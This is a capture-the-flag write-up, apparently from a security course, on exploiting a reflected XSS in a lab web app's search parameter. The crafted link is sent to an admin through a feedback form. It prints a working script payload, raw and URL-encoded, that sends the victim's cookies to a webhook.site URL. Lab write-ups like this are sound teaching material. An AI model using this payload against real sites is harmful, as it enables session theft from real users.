# **Challenge – My favourite cookies**

## **Vulnerability**

**Reflected Cross-Site Scripting (XSS) leading to cookie exfiltration.**
User-controlled input is reflected into the search parameter without proper sanitization, allowing arbitrary JavaScript execution in the admin’s browser when he clicks a crafted URL.

## **Where**

The vulnerability is present in the **search parameter of the application**, hosted at:

```
http://ssof2526.challenges.cwte.me:25251
```

Additionally, a **feedback form with a URL input** allows submitting a link that the **admin will later click**, which makes exploitation against the admin possible.

## **Impact**

An attacker can:

* Execute arbitrary JavaScript in the **admin’s browser**
* Steal the **admin’s cookies**, including the privileged `SECRET` cookie

This is a **stored delivery of a reflected XSS payload**, used to attack a different victim (the admin).

## **Notes**

* The vulnerability is the same reflected XSS found in the first challenge.
* The key difference is that now the **payload is delivered to the admin**.
* The attack relies on:

  * The admin **clicking attacker-controlled URLs**
  * The absence of **input validation or output encoding**
* The `window.location` object is used to **exfiltrate cookies** to an external server.
* The payload must be **URL-encoded** to be safely transmitted as a query parameter.

## **Steps to Reproduce**

1. Prepare a **webhook endpoint** to receive stolen cookies:

   ```
   https://webhook.site/4751c11a-0772-4c92-804f-66c4048d4c44
   ```

2. Craft the following **JavaScript payload** to steal cookies:

   ```html
   "><script>
   window.location='https://webhook.site/4751c11a-0772-4c92-804f-66c4048d4c44?cookie=' + document.cookie
   </script>
   ```

3. URL-encode the payload so it can be safely used inside a GET parameter:

   ```
   %22%3E%3Cscript%3E%20window.location%3D%27https%3A%2F%2Fwebhook.site%2F4751c11a-0772-4c92-804f-66c4048d4c44%3Fcookie%3D%27%20%2B%20document.cookie%20%3C%2Fscript%3E
   ```

4. Construct the final malicious URL:

   ```
   http://ssof2526.challenges.cwte.me:25251/?search=%22%3E%3Cscript%3E%20window.location%3D%27https%3A%2F%2Fwebhook.site%2F4751c11a-0772-4c92-804f-66c4048d4c44%3Fcookie%3D%27%20%2B%20document.cookie%20%3C%2Fscript%3E
   ```

5. Submit this URL using the **feedback form’s URL input field**, which is later reviewed by the admin.

6. When the **admin clicks the malicious link**, the injected JavaScript runs in his browser.

7. The script executes:

   ```js
   document.cookie
   ```

   and redirects the browser to the webhook with the cookies appended as a URL parameter.

8. The webhook logs the incoming request, revealing the **admin’s cookies**, including the `SECRET` value.

9. Extract the admin’s `SECRET` and submit it as the challenge flag.